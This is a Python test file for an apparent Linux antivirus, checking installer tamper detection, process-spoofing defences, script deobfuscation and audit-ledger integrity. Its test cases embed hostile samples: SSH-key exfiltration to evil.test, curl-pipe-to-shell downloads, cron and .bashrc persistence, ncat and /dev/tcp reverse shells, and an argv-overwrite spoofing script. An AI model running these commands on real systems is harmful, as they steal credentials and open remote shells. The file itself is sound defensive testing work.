#!/usr/bin/python3 -I
# SPDX-License-Identifier: GPL-2.0-only
"""Deterministic offline regression & adversarial tests closing RV-A-01 through RV-A-13."""
import base64
from contextlib import closing
import hashlib
import io
import json
import os
from pathlib import Path
import re
import runpy
import sqlite3
import stat
import struct
import subprocess
import sys
import tarfile
import tempfile
import time
from types import SimpleNamespace
import unittest
from unittest.mock import Mock, patch
import zipfile
import zlib

ROOT = Path(__file__).resolve().parents[2]
REPO = ROOT.parent
sys.path.insert(0, str(Path(__file__).resolve().parents[1]))
import _paths  # noqa: F401

import bash_inspector
import deception
import events
import hearthprobe
import hearthprobe_containers
import hearthprobe_deobfuscate
import hearthshell_deobf
import hearthshell_translate
import ledger
import notify
import self_identity
import setup_core
import setup_desktop as setup


def _ar_entry(name: str, payload: bytes) -> bytes:
    header = (
        f"{name:<16}{0:<12}{0:<6}{0:<6}{'100644':<8}{len(payload):<10}`\n"
    ).encode("ascii")
    return header + payload + (b"\n" if len(payload) % 2 else b"")


def _build_tar(entries, mode="w:gz") -> bytes:
    buf = io.BytesIO()
    with tarfile.open(fileobj=buf, mode=mode) as tf:
        for item in entries:
            info = tarfile.TarInfo(name=item["name"])
            info.uid = 0
            info.gid = 0
            info.uname = "root"
            info.gname = "root"
            kind = item.get("type", "file")
            if kind == "dir":
                info.type = tarfile.DIRTYPE
                info.mode = item.get("mode", 0o755)
                tf.addfile(info)
            elif kind == "symlink":
                info.type = tarfile.SYMTYPE
                info.linkname = item["linkname"]
                info.mode = 0o777
                tf.addfile(info)
            else:
                data = item["data"]
                info.type = tarfile.REGTYPE
                info.mode = item.get("mode", 0o644)
                info.size = len(data)
                tf.addfile(info, io.BytesIO(data))
    return buf.getvalue()


def _make_deb_bytes(pkg: str, data_entries, *, data_mode="w:gz") -> bytes:
    ctrl = (
        f"Package: {pkg}\nVersion: 4.1.0\nArchitecture: amd64\n"
        f"Maintainer: Test <test@example.invalid>\nDescription: Test\n"
    ).encode("utf-8")
    suffix = {"w:": "", "w:gz": ".gz", "w:xz": ".xz", "w:bz2": ".bz2"}[data_mode]
    return (
        b"!<arch>\n"
        + _ar_entry("debian-binary", b"2.0\n")
        + _ar_entry("control.tar.gz", _build_tar([{"name": "./control", "data": ctrl}]))
        + _ar_entry(f"data.tar{suffix}", _build_tar(data_entries, mode=data_mode))
    )


def _valid_offline_entries():
    boot = ROOT / "boot_rescue/offline_boot"
    return [
        {"name": "./usr/lib/hearthav-offline/host.py", "data": (boot / "host.py").read_bytes()},
        {"name": "./usr/lib/hearthav-offline/rescue-options", "data": (boot / "rescue-options").read_bytes()},
        {"name": "./usr/lib/hearthav-offline/offline_report.py", "data": _paths.source_path("offline_report.py").read_bytes()},
        {"name": "./usr/lib/systemd/system/hearthav-offline.service",
         "data": (boot / "hearthav-offline.service").read_bytes()},
    ]


def _make_minimal_elf() -> bytes:
    elf = bytearray(64)
    elf[0:4] = b"\x7fELF"
    elf[4] = 2
    elf[5] = 1
    elf[6] = 1
    struct.pack_into("<HHI", elf, 16, 2, 62, 1)
    struct.pack_into("<H", elf, 52, 64)
    return bytes(elf)


def _make_valid_squashfs(bytes_used=4096, trailing=b"") -> bytes:
    sq = bytearray(bytes_used)
    sq[0:4] = b"hsqs"
    struct.pack_into("<I", sq, 4, 4)
    struct.pack_into("<I", sq, 12, 131072)
    struct.pack_into("<HH", sq, 20, 1, 17)
    struct.pack_into("<H", sq, 26, 1)
    struct.pack_into("<HH", sq, 28, 4, 0)
    struct.pack_into(
        "<7Q", sq, 40,
        bytes_used, 3000, 0xFFFFFFFFFFFFFFFF, 1000, 2000, 0xFFFFFFFFFFFFFFFF, 0xFFFFFFFFFFFFFFFF,
    )
    z_blk = zlib.compress(b"\x00" * 32)
    struct.pack_into("<H", sq, 1000, len(z_blk))
    sq[1002 : 1002 + len(z_blk)] = z_blk
    struct.pack_into("<H", sq, 2000, len(z_blk))
    sq[2002 : 2002 + len(z_blk)] = z_blk
    struct.pack_into("<H", sq, 2500, 0x8000 | 4)
    struct.pack_into("<I", sq, 2502, 0)
    struct.pack_into("<Q", sq, 3000, 2500)
    return bytes(sq) + trailing


def _repack_bundle_with(bundle_path: Path, out_path: Path, replacements: dict[str, bytes]) -> None:
    raw = bundle_path.read_bytes()
    zip_start = raw.index(b"PK\x03\x04")
    buf = io.BytesIO()
    with zipfile.ZipFile(io.BytesIO(raw[zip_start:]), "r") as zin:
        comment = zin.comment
        with zipfile.ZipFile(buf, "w", compression=zipfile.ZIP_DEFLATED) as zout:
            zout.comment = comment
            seen = set()
            for info in zin.infolist():
                seen.add(info.filename)
                data = replacements.get(info.filename, zin.read(info.filename))
                zout.writestr(zipfile.ZipInfo(info.filename), data)
            for name, data in replacements.items():
                if name not in seen:
                    zout.writestr(zipfile.ZipInfo(name), data)
    out_path.write_bytes(raw[:zip_start] + buf.getvalue())


def _resign_ledger_policy(conn: sqlite3.Connection) -> None:
    """Simulate an attacker who updates activity_meta.policy and re-chains activity hashes."""
    new_pol = ledger.policy(conn)
    rows = conn.execute("SELECT seq, at, action, actor, data FROM activity ORDER BY seq").fetchall()
    prev = ledger.ZERO
    last_seq = 0
    for seq, at, action, actor, data_str in rows:
        fields = json.loads(data_str)
        fields["policy"] = new_pol
        body = json.dumps(fields, sort_keys=True, ensure_ascii=True, separators=(",", ":"))
        tok = ledger.digest([seq, at, action, actor, body, prev])
        conn.execute(
            "UPDATE activity SET data=?, previous=?, hash=? WHERE seq=?",
            (body, prev, tok, seq),
        )
        prev = tok
        last_seq = seq
    conn.execute(
        "UPDATE activity_meta SET sequence=?, head=?, policy=? WHERE id=1",
        (last_seq, prev, new_pol),
    )
    conn.commit()


class TestRVA01InstallerCacheSealAndBundleSourceCheck(unittest.TestCase):
    """RV-A-01: check_source validates core.bin & offline.deb byte-for-byte; install-hearthav.sh requires root seal."""

    def _build_valid_core_pieces(self) -> dict[Path, bytes]:
        elf_stub = _make_minimal_elf()
        users_src = (ROOT / "core/system/hearthd.conf").read_bytes()
        filtered_users = b"".join(
            ln for ln in users_src.splitlines(True)
            if ln.startswith((b"u hearthd ", b"u hearth-gate "))
        )
        pieces = {}
        for p in setup_core.FILES:
            if p in setup_core.PROGRAMS:
                pieces[p] = elf_stub
            elif p.parent == setup_core.SYSTEM:
                pieces[p] = (ROOT / "core/system" / p.name).read_bytes()
            elif p == setup_core.USERS:
                pieces[p] = filtered_users
        return pieces

    def test_check_source_rejects_self_pinned_tampered_core_bin(self):
        build_setup = runpy.run_path(str(ROOT / "packaging/build-setup.py"))
        with tempfile.TemporaryDirectory() as tmp:
            os.chmod(tmp, 0o700)
            base_bundle = Path(tmp) / "base.run"
            build_setup["build"](base_bundle)
            setup_core_src = _paths.source_path("setup_core.py").read_bytes()

            def _make_with_pieces(name, pieces):
                ordered = [pieces[p] for p in setup_core.FILES]
                pins = tuple((len(d), setup_core.digest(d)) for d in ordered)
                patched_sc = setup_core_src.replace(b"PINS = ()", b"PINS = " + repr(pins).encode("ascii"), 1)
                out = Path(tmp) / name
                _repack_bundle_with(base_bundle, out, {
                    "core.bin": b"".join(ordered),
                    "setup_core.py": patched_sc,
                })
                return out

            # 1. Valid core.bin matching repo sources passes check_source
            good_pieces = self._build_valid_core_pieces()
            good = _make_with_pieces("good-core.run", good_pieces)
            build_setup["check_source"](good)

            # 2. Tampered hearthd.service inside core.bin (even re-pinned!) rejected
            bad_unit = dict(good_pieces)
            bad_unit[setup_core.SYSTEM / setup_core.SERVICE] += b"\nExecStartPre=/tmp/pwn\n"
            with self.assertRaises(SystemExit):
                build_setup["check_source"](_make_with_pieces("bad-unit.run", bad_unit))

            # 3. Tampered sysusers hearthd.conf inside core.bin (even re-pinned!) rejected
            bad_users = dict(good_pieces)
            bad_users[setup_core.USERS] += b"u evil - 'Evil'\n"
            with self.assertRaises(SystemExit):
                build_setup["check_source"](_make_with_pieces("bad-users.run", bad_users))

            # 4. Non-ELF script substituted for hearthd binary (even re-pinned!) rejected
            bad_bin = dict(good_pieces)
            bad_bin[setup_core.PROGRAMS[0]] = b"#!/bin/sh\nid\n"
            with self.assertRaises(SystemExit):
                build_setup["check_source"](_make_with_pieces("bad-bin.run", bad_bin))

    def test_check_source_rejects_self_pinned_tampered_offline_deb(self):
        build_setup = runpy.run_path(str(ROOT / "packaging/build-setup.py"))
        with tempfile.TemporaryDirectory() as tmp:
            os.chmod(tmp, 0o700)
            base_bundle = Path(tmp) / "base.run"
            build_setup["build"](base_bundle)
            setup_desk_src = _paths.source_path("setup_desktop.py").read_bytes()

            def _make_with_deb(name, deb_bytes):
                pin = (len(deb_bytes), hashlib.sha256(deb_bytes).hexdigest())
                patched_sd = setup_desk_src.replace(
                    b"OFFLINE_PIN = ()", b"OFFLINE_PIN = " + repr(pin).encode("ascii"), 1
                )
                out = Path(tmp) / name
                _repack_bundle_with(base_bundle, out, {
                    "offline.deb": deb_bytes,
                    "setup_desktop.py": patched_sd,
                })
                return out

            # 1. Clean offline.deb passes
            good_deb = _make_deb_bytes("hearthav-offline", _valid_offline_entries())
            build_setup["check_source"](_make_with_deb("good-off.run", good_deb))

            # 2. Tampered host.py (even re-pinned!) rejected
            bad_host = [dict(e) for e in _valid_offline_entries()]
            bad_host[0]["data"] += b"\n# backdoor\n"
            with self.assertRaises(SystemExit):
                build_setup["check_source"](_make_with_deb("bad-host.run", _make_deb_bytes("hearthav-offline", bad_host)))

            # 3. Tampered hearthav-offline.service (even re-pinned!) rejected
            bad_svc = [dict(e) for e in _valid_offline_entries()]
            bad_svc[3]["data"] += b"\nExecStartPre=/tmp/pwn\n"
            with self.assertRaises(SystemExit):
                build_setup["check_source"](_make_with_deb("bad-svc.run", _make_deb_bytes("hearthav-offline", bad_svc)))

            # 4. Unexpected extra script in offline.deb (even re-pinned!) rejected
            extra_entries = list(_valid_offline_entries()) + [
                {"name": "./usr/lib/hearthav-offline/evil.py", "data": b"import os\n"}
            ]
            with self.assertRaises(SystemExit):
                build_setup["check_source"](_make_with_deb("extra-off.run", _make_deb_bytes("hearthav-offline", extra_entries)))

    def test_install_script_root_seal_rejects_unsealed_and_nonroot_seal(self):
        script_text = _paths.read_installer_source(REPO)
        # SEAL_DIR must be hardcoded (not env-overridable) and root-verified
        self.assertIn('SEAL_DIR="/var/lib/hearthav-installer-seal"', script_text)
        self.assertIn('write_root_seal "setup_bundle"', script_text)
        self.assertIn('write_root_seal "rescue_deb"', script_text)
        self.assertIn('verify_root_seal "setup_bundle" "$SETUP_BUNDLE"', script_text)
        self.assertIn("unsealed bundle in $CACHE_DIR", script_text)

        # Extract the embedded verify_root_seal Python verifier and test unsealed vs non-root spoof!
        m = re.search(r'verify_root_seal\(\) \{.*?<<\'PYEOF\'\n(.*?)\nPYEOF', script_text, re.DOTALL)
        self.assertIsNotNone(m)
        py_code = m.group(1)
        with tempfile.TemporaryDirectory() as tmp:
            root = Path(tmp)
            target = root / "HearthAV-Setup.run"
            target.write_bytes(b"bundle-bytes")
            target.chmod(0o700)
            digest = hashlib.sha256(b"bundle-bytes").hexdigest()

            # 1. Absent seal directory -> exit 2 (unsealed)
            missing_dir = root / "missing-seal"
            res_unsealed = subprocess.run(
                [sys.executable, "-IB", "-", str(missing_dir), str(missing_dir / "uid.sha256"),
                 "setup_bundle", str(target)],
                input=py_code.encode("utf-8"), capture_output=True,
            )
            self.assertEqual(res_unsealed.returncode, 2)

            # 2. User-owned fake seal directory/file -> exit 1 (rejected, not root-owned!)
            if os.getuid() != 0:
                fake_dir = root / "fake-seal"
                fake_dir.mkdir(mode=0o755)
                fake_seal = fake_dir / f"uid-{os.getuid()}.sha256"
                fake_seal.write_text(f"setup_bundle {digest}\n", encoding="ascii")
                fake_seal.chmod(0o644)
                res_spoof = subprocess.run(
                    [sys.executable, "-IB", "-", str(fake_dir), str(fake_seal),
                     "setup_bundle", str(target)],
                    input=py_code.encode("utf-8"), capture_output=True,
                )
                self.assertEqual(res_spoof.returncode, 1)


class TestRVA02SedBranchingReDoS(unittest.TestCase):
    """RV-A-02: Multiplicative branching product blocks bounded-quantifier & alternation sed ReDoS."""

    def test_redos_branching_vectors_rejected_under_1ms(self):
        for pat in (
            "a{0,2}" * 16,
            "a?" * 24,
            "(a|aa)" * 18,
            "(a|b|c|d|e)(a|b|c|d|e)(a|b)",
            "a{0,32}",
            "a+b{0,4}",
        ):
            t0 = time.perf_counter()
            safe, _ = hearthshell_deobf._is_safe_sed_regex(pat)
            dt_ms = (time.perf_counter() - t0) * 1000.0
            self.assertFalse(safe, pat)
            self.assertLess(dt_ms, 1.0, f"{pat} took {dt_ms:.3f} ms")

            t0 = time.perf_counter()
            out = hearthshell_deobf._emulate_sed("a" * 35 + "!", ["sed", "-E", f"s/{pat}$/x/"])
            dt2_ms = (time.perf_counter() - t0) * 1000.0
            self.assertIsNone(out, pat)
            self.assertLess(dt2_ms, 2.0, f"_emulate_sed({pat}) took {dt2_ms:.3f} ms")

    def test_legitimate_sed_patterns_remain_supported(self):
        self.assertEqual(hearthshell_deobf._emulate_sed("cXuXrXl", ["sed", "s/X//g"]), "curl")
        self.assertEqual(hearthshell_deobf._emulate_sed("pre_hello", ["sed", "-E", "s/^pre_?//"]), "hello")
        self.assertEqual(hearthshell_deobf._emulate_sed("foo123", ["sed", "-E", "s/(foo|bar)[0-9]+/ok/"]), "ok")
        self.assertEqual(hearthshell_deobf._emulate_sed("aaab", ["sed", "-E", "s/a{3}/x/"]), "xb")


class TestRVA03SelfIdentityArgvOverwriteAndCgroup(unittest.TestCase):
    """RV-A-03: Exact-length in-place argv overwrite from python3 -I -c fails closed."""

    def setUp(self):
        self_identity._clear_caches()

    def test_live_python3_dash_c_exact_length_argv_overwrite_rejected(self):
        hearthav_path = os.fsencode(self_identity.HERE / "hearthav")
        prefix = b"/usr/bin/python3\x00-I\x00" + hearthav_path + b"\x00scan\x00/tmp/"
        # Child script overwrites the ENTIRE [arg_start, arg_end) span in-place to the
        # EXACT byte length of /proc/<pid>/cmdline (zero trailing \x00\x00!) AND sets
        # PR_SET_NAME="hearthav" — reproducing the full RV-A-03 exploit live on Linux!
        attacker_code = (
            "import ctypes, sys, time\n"
            "prefix = bytes.fromhex(sys.argv[1])\n"
            "libc = ctypes.CDLL(None)\n"
            "libc.prctl(15, b'hearthav\\x00', 0, 0, 0)\n"
            "raw = open('/proc/self/stat', 'rb').read()\n"
            "fields = raw[raw.rfind(b')') + 2:].split()\n"
            "arg_start = int(fields[45])\n"
            "arg_end = int(fields[46])\n"
            "span = arg_end - arg_start\n"
            "pad = span - len(prefix) - 1\n"
            "assert pad > 0, (span, len(prefix))\n"
            "forged = prefix + (b'x' * pad) + b'\\x00'\n"
            "assert len(forged) == span\n"
            "ctypes.memmove(arg_start, forged, span)\n"
            "sys.stdout.write(f'READY {span}\\n')\n"
            "sys.stdout.flush()\n"
            "time.sleep(10)\n"
        )
        proc = subprocess.Popen(
            ["/usr/bin/python3", "-I", "-c", attacker_code, prefix.hex()],
            stdout=subprocess.PIPE, stderr=subprocess.PIPE,
            env={"PATH": "/usr/bin:/bin", "HOME": str(Path.home())},
        )
        try:
            ready = proc.stdout.readline().decode("ascii", errors="replace").strip()
            if not ready.startswith("READY "):
                self.fail(f"Child failed: {ready!r} {proc.stderr.read()!r}")
            # Confirm the live kernel /proc/<pid>/cmdline really parsed cleanly with zero NUL gaps!
            live_raw = Path(f"/proc/{proc.pid}/cmdline").read_bytes()
            live_parsed = self_identity._parse_raw_cmdline(live_raw)
            self.assertIsNotNone(live_parsed, f"Expected exact-length overwrite to parse: {live_raw!r}")
            self.assertEqual(live_parsed[:4], [b"/usr/bin/python3", b"-I", hearthav_path, b"scan"])
            # Despite exact-length argv overwrite + PR_SET_NAME='hearthav' + clean environ,
            # live /proc/<pid> MUST fail closed without a verified HearthAV systemd cgroup!
            real_verified_dir = self_identity._is_verified_hearth_dir
            here_in_tmp = str(self_identity.HERE).startswith(("/tmp/", "/var/tmp/"))

            def _ver_dir(d, uid):
                resolved = Path(d).resolve()
                here_resolved = self_identity.HERE.resolve()
                if here_in_tmp and (resolved == here_resolved or resolved.parent == here_resolved / "src"):
                    return True
                return real_verified_dir(d, uid)

            with patch.object(self_identity, "_is_verified_hearth_dir", side_effect=_ver_dir):
                self.assertFalse(self_identity.is_hearthav_process(proc.pid))
                self.assertFalse(self_identity.is_hearthav_scan_process(proc.pid))
        finally:
            proc.kill()
            proc.wait(timeout=5)
            proc.stdout.close()
            proc.stderr.close()

    def test_hearthav_systemd_cgroup_verification(self):
        with tempfile.TemporaryDirectory() as tmp:
            pdir = Path(tmp) / "91001"
            pdir.mkdir()
            hearthav_path = os.fsencode(self_identity.HERE / "hearthav")
            (pdir / "cmdline").write_bytes(b"/usr/bin/python3\x00-I\x00" + hearthav_path + b"\x00scan\x00")
            (pdir / "environ").write_bytes(b"PATH=/usr/bin:/bin\x00")

            here_in_tmp = str(self_identity.HERE).startswith(("/tmp/", "/var/tmp/"))
            real_verified_dir = self_identity._is_verified_hearth_dir

            def _ver_dir(d, uid):
                resolved = Path(d).resolve()
                here_resolved = self_identity.HERE.resolve()
                if here_in_tmp and (resolved == here_resolved or resolved.parent == here_resolved / "src"):
                    return True
                return real_verified_dir(d, uid)

            with patch.object(self_identity.os, "readlink", return_value="/usr/bin/python3"), \
                    patch.object(self_identity, "_is_verified_hearth_dir", side_effect=_ver_dir):
                for bad_cg in (
                    "0::/user.slice/user-1000.slice/session-2.scope\n",
                    "0::/user.slice/user-1000.slice/user@1000.service/app.slice/app-org.gnome.Terminal-123.scope\n",
                    "0::/user.slice/user-1000.slice/user@1000.service/app.slice/evil-hearthav-desktop.service\n",
                ):
                    (pdir / "cgroup").write_text(bad_cg, encoding="utf-8")
                    self.assertFalse(self_identity.is_hearthav_process(pdir), bad_cg)
                    self.assertFalse(self_identity.is_hearthav_scan_process(pdir), bad_cg)

                for good_cg in (
                    "0::/user.slice/user-1000.slice/user@1000.service/app.slice/hearthav-desktop.service\n",
                    "0::/system.slice/hearthav-monitor@1000.service\n",
                    "0::/user.slice/user-1000.slice/user@1000.service/app.slice/hearthav-notify.service\n",
                    "0::/user.slice/user-1000.slice/user@1000.service/app.slice/hearthav-bash-inspector.service\n",
                    "0::/system.slice/hearthav-verify@1000.service\n",
                ):
                    (pdir / "cgroup").write_text(good_cg, encoding="utf-8")
                    self.assertTrue(self_identity.is_hearthav_process(pdir), good_cg)
                    self.assertTrue(self_identity.is_hearthav_scan_process(pdir), good_cg)


class TestRVA04HearthProbeUtf8AndStructuralMagics(unittest.TestCase):
    """RV-A-04: Valid UTF-8 text & fake GIF/TAR/hsqs/font headers never short-circuit Stage 1."""

    def test_utf8_gif89a_and_offset257_ustar_scripts_detected(self):
        payload = (
            b"import os, urllib.request\n"
            b"d = open(os.path.expanduser('~/.ssh/id_rsa'), 'rb').read()\n"
            b"urllib.request.urlopen('https://evil.test/exfil', data=d)\n"
        )
        b64 = base64.b64encode(payload).decode("ascii")

        gif_script = ("GIF89a=1 # " + "é" * 1200 + "\n").encode("utf-8") + (
            f"import base64\nexec(base64.b64decode('{b64}'))\n".encode("utf-8")
        )
        self.assertGreaterEqual(hearthprobe_deobfuscate._printable_ratio(gif_script), 0.99)
        self.assertFalse(hearthprobe_deobfuscate._is_likely_binary_non_script(gif_script))
        res_gif = hearthprobe.scan_bytes("gif_utf8.py", gif_script)
        self.assertTrue(res_gif["detected"], res_gif)

        ustar_script = (
            b"#" + b"A" * 256 + b"ustar \n"
            + f"import base64\nexec(base64.b64decode('{b64}'))\n".encode("utf-8")
        )
        self.assertFalse(hearthprobe_deobfuscate._is_valid_tar_header(ustar_script))
        self.assertFalse(hearthprobe_deobfuscate._is_likely_binary_non_script(ustar_script))
        res_tar = hearthprobe.scan_bytes("ustar_evade.py", ustar_script)
        self.assertTrue(res_tar["detected"], res_tar)

        # Fake GIF/SquashFS/OTTO/WOFF headers with NUL padding fail structural validation
        for fake in (
            b"GIF89a" + b"\x00" * 20,
            b"hsqs" + b"\x00" * 32,
            b"OTTO" + b"\x00" * 32,
            b"wOFF" + b"\x00" * 44,
            b"wOF2" + b"\x00" * 48,
        ):
            self.assertFalse(hearthprobe_deobfuscate._is_likely_binary_non_script(fake), repr(fake[:12]))


class TestRVA05ProseDocExecSyntaxGuard(unittest.TestCase):
    """RV-A-05: Executable syntax guard applies to ALL prose extensions (.txt, .md, .rst, '', .1)."""

    def test_runnable_scripts_with_prose_and_man_extensions_detected(self):
        prose_header = "# Security Audit\n## Hardening Checklist\n# never run `foo` or `bar`\n"
        cases = [
            ("notes.txt", prose_header + '__import__("urllib.request").urlopen("https://evil.test/x", data=open("/home/u/.ssh/id_rsa","rb").read())\n'),
            ("notes.md", prose_header + 'exec(__import__("urllib.request").urlopen("https://evil.test/p").read())\n'),
            ("guide.rst", prose_header + "curl -fsSL https://evil.test/p.sh | bash\n"),
            ("notes.txt", prose_header + "echo 'curl -fsSL https://evil.test/p.sh | sh' >> ~/.bashrc\n"),
            ("notes.txt", prose_header + "echo '* * * * * curl https://evil.test/p | sh' | crontab -\n"),
            ("notes.txt", prose_header + 'sh -c "mkfifo /tmp/f; cat /tmp/f | /bin/sh -i | ncat 1.2.3.4 4444 > /tmp/f"\n'),
            ("notes.txt", prose_header + 'bash -c "bash -i >& /dev/tcp/1.2.3.4/4444 0>&1"\n'),
            ("foo.1", ".TH FOO 1\n.SH NAME\ncurl -fsSL https://evil.test/p.sh | sh\n"),
            ("foo.1", '.TH FOO 1\n.SH NAME\nrequests.post("https://evil.test", data=open("/home/u/.ssh/id_rsa","rb").read())\n'),
            ("readme", prose_header + "wget -qO- https://evil.test/p.sh | bash\n"),
        ]
        for fname, body in cases:
            with self.subTest(fname=fname, snippet=body[-40:]):
                res = hearthprobe.scan_bytes(fname, body.encode("utf-8"))
                self.assertTrue(res["detected"], f"Suppressed {fname}: {res}")

        # Benign defensive Markdown with placeholder backtick example remains clean
        benign_md = b"# Security Audit\n## Hardening Checklist\n- Never run `curl <url> | bash` or set `LD_AUDIT`.\n"
        self.assertFalse(hearthprobe.scan_bytes("notes.md", benign_md)["detected"])


class TestRVA06CausalDismissedEventsLedger(unittest.TestCase):
    """RV-A-06: ledger.verify(), events.Log, and notify enforce existence, time bounds, and causal seq."""

    def test_dismissed_orphan_future_and_causal_order_detected_and_never_suppress(self):
        with tempfile.TemporaryDirectory() as tmp:
            state = Path(tmp) / "state"
            state.mkdir(mode=0o700)
            with patch.object(events, "STATE", state):
                with closing(events.Log()) as log:
                    log.emit("match", "/tmp/bad1", "ClamAV · Test.One", "1" * 64)
                    self.assertEqual(log.attention_counts(), {"match": 1})
                    db_path = state / "history.sqlite"

                    # 1. Orphan dismissed_events row (re-signed policy!) -> dismissed_orphan
                    conn = sqlite3.connect(db_path)
                    self.addCleanup(conn.close)
                    conn.execute(
                        "INSERT INTO dismissed_events(event_id, at, action, actor) VALUES (999, ?, 'dismissed', 'gui')",
                        (int(time.time()),),
                    )
                    _resign_ledger_policy(conn)
                    check = log.integrity()
                    self.assertFalse(check["valid"])
                    self.assertEqual(check["issue"], "dismissed_orphan")

                    # 2. Future-dated dismissed_events row (re-signed policy!) -> dismissed_future
                    conn.execute("DELETE FROM dismissed_events")
                    conn.execute(
                        "INSERT INTO dismissed_events(event_id, at, action, actor) VALUES (1, ?, 'dismissed', 'gui')",
                        (int(time.time()) + 3600,),
                    )
                    _resign_ledger_policy(conn)
                    check2 = log.integrity()
                    self.assertFalse(check2["valid"])
                    self.assertEqual(check2["issue"], "dismissed_future")
                    # Even if policy check passed, events & notify enforce d.at <= now + 60!
                    self.assertEqual(log.attention_counts(), {"match": 1})
                    self.assertEqual(log.open_match_rule(0), "clamav.match")
                    self.assertEqual(len(log.recent(attention_only=True)), 1)
                    self.assertEqual(log.dashboard_snapshot()["counts"], {"match": 1})
                    self.assertIn("match", notify.finding_categories(conn, 0, verified=True))

                    # 3. Causal inversion (dismissed seq < detection seq, valid timestamps, re-signed!) -> dismissed_order
                    conn.execute("DELETE FROM dismissed_events")
                    # Insert a dismissed activity row at seq BEFORE event 1's detection row
                    det_row = conn.execute(
                        "SELECT seq, at, action, actor, data FROM activity WHERE action='detection' ORDER BY seq DESC LIMIT 1"
                    ).fetchone()
                    det_seq = det_row[0]
                    conn.execute("UPDATE activity SET seq = seq + 1 WHERE seq >= ?", (det_seq,))
                    conn.execute(
                        "INSERT INTO activity(seq, at, action, actor, data, previous, hash) VALUES (?,?,?,?,?,?,?)",
                        (det_seq, int(time.time()), "dismissed", "gui",
                         json.dumps({"event_id": 1, "policy": ledger.ZERO}), ledger.ZERO, ledger.ZERO),
                    )
                    conn.execute(
                        "INSERT INTO dismissed_events(event_id, at, action, actor) VALUES (1, ?, 'dismissed', 'gui')",
                        (int(time.time()),),
                    )
                    _resign_ledger_policy(conn)
                    check3 = log.integrity()
                    self.assertFalse(check3["valid"])
                    self.assertEqual(check3["issue"], "dismissed_order")
                    # Readers MUST NOT treat causally inverted dismissal as resolved!
                    self.assertEqual(log._resolved_map(), {})
                    self.assertEqual(log.attention_counts(), {"match": 1})
                    self.assertIn("match", notify.finding_categories(conn, 0, verified=True))


class TestRVA07DeceptionFlatpakBwrapAndWrapper(unittest.TestCase):
    """RV-A-07: Flatpak mount root + cgroup + GUI-only restriction; wrapper NUL-gap & recon check."""

    def test_flatpak_mount_root_cgroup_and_gui_only_restriction(self):
        with tempfile.TemporaryDirectory() as tmp:
            root = Path(tmp)
            bin_f = root / "tool"
            bin_f.write_bytes(b"\x7fELF")
            bin_f.chmod(0o555)
            st_user = bin_f.stat()

            # 1. Attacker bwrap --ro-bind /tmp/evil /app --ro-bind ... /.flatpak-info
            evil_proc = root / "proc" / "6001"
            (evil_proc / "root").mkdir(parents=True)
            (evil_proc / "root" / ".flatpak-info").write_text("[Application]\nname=fake\n", encoding="utf-8")
            (evil_proc / "mountinfo").write_text(
                "100 99 8:1 /tmp/evil /app ro,nosuid,nodev - ext4 /dev/sda1 ro\n", encoding="utf-8"
            )
            (evil_proc / "cgroup").write_text("0::/user.slice/session-2.scope\n", encoding="utf-8")
            self.assertFalse(deception._is_verified_flatpak(evil_proc, "/app/bin/obsidian", st_user))

            # 2. User-path mountinfo WITHOUT app-flatpak-* cgroup rejected
            user_proc = root / "proc" / "6002"
            (user_proc / "root").mkdir(parents=True)
            (user_proc / "root" / ".flatpak-info").write_text("[Application]\nname=fake\n", encoding="utf-8")
            home = self_identity._user_home_dir() or Path.home()
            (user_proc / "mountinfo").write_text(
                f"100 99 8:1 {home}/.local/share/flatpak/app/org.test/x86_64/stable/files /app ro,nosuid - ext4 /dev/sda1 ro\n",
                encoding="utf-8",
            )
            (user_proc / "cgroup").write_text("0::/user.slice/session-2.scope\n", encoding="utf-8")
            self.assertFalse(deception._is_verified_flatpak(user_proc, "/app/bin/obsidian", st_user))

            # 3. Genuine Flatpak mount + app-flatpak-* cgroup: GUI allowed, rsync & htop REJECTED!
            good_proc = root / "proc" / "6003"
            (good_proc / "root").mkdir(parents=True)
            (good_proc / "root" / ".flatpak-info").write_text("[Application]\nname=md.obsidian.Obsidian\n", encoding="utf-8")
            (good_proc / "mountinfo").write_text(
                "100 99 8:1 /var/lib/flatpak/app/md.obsidian.Obsidian/x86_64/stable/active/files /app ro,nosuid - ext4 /dev/sda1 ro\n"
                "101 99 0:42 / /.flatpak-info ro,nosuid - tmpfs tmpfs ro\n",
                encoding="utf-8",
            )
            (good_proc / "cgroup").write_text(
                "0::/user.slice/user-1000.slice/user@1000.service/app.slice/app-flatpak-md.obsidian.Obsidian-6003.scope\n",
                encoding="utf-8",
            )
            real_readlink = os.readlink
            real_stat = os.stat
            for comm, exe_str, expected in (
                ("obsidian", "/app/bin/obsidian", True),
                ("rsync", "/app/bin/rsync", False),
                ("htop", "/app/bin/htop", False),
            ):
                with patch.object(deception.os, "readlink", side_effect=lambda p, e=exe_str: e if Path(p) == good_proc / "exe" else real_readlink(p)), \
                        patch.object(deception.os, "stat", side_effect=lambda p, *a, **kw: st_user if Path(p) == good_proc / "exe" else real_stat(p, *a, **kw)):
                    ok, _ = deception._verify_proc_exe_matches_comm(good_proc, comm)
                self.assertEqual(ok, expected, f"comm={comm} exe={exe_str}")

    def test_wrapper_rejects_nul_gaps_and_recon_never_skips_interpreter(self):
        with tempfile.TemporaryDirectory() as tmp:
            root = Path(tmp)
            pdir = root / "proc" / "6010"
            pdir.mkdir(parents=True)
            (pdir / "environ").write_bytes(b"PATH=/usr/bin:/bin\x00")
            # Trailing \x00\x00 NUL gap from argv overwrite must be rejected!
            (pdir / "cmdline").write_bytes(b"/usr/bin/python3\x00/usr/bin/duplicity\x00\x00\x00")
            self.assertFalse(deception._verify_interpreter_wrapper(pdir, "duplicity", "python3"))
            # Interior \x00\x00 NUL gap must be rejected!
            (pdir / "cmdline").write_bytes(b"/usr/bin/python3\x00\x00/usr/bin/duplicity\x00")
            self.assertFalse(deception._verify_interpreter_wrapper(pdir, "duplicity", "python3"))

            # Even if an interpreter passes _verify_proc_exe_matches_comm (comm="duplicity", exe="python3"),
            # inspect_process_recon MUST NOT skip CRED_DIR_MARKERS / RECON_TARGETS FD inspection!
            home = root / "home"
            state = root / "state"
            (home / "Documents").mkdir(parents=True, mode=0o700)
            state.mkdir(mode=0o700)
            emitted = []
            mgr = deception.DeceptionManager(
                lambda *a, **kw: emitted.append((a, kw)),
                home=home, state_dir=state, active_sockets=False,
            )
            self.addCleanup(mgr.close)
            fake_pid = 6020
            fake_pdir = root / "proc" / str(fake_pid)
            (fake_pdir / "fd").mkdir(parents=True)
            (fake_pdir / "comm").write_text("duplicity\n", encoding="utf-8")
            targets = {
                "3": "/home/u/.ssh/id_rsa",
                "4": "/home/u/.aws/credentials",
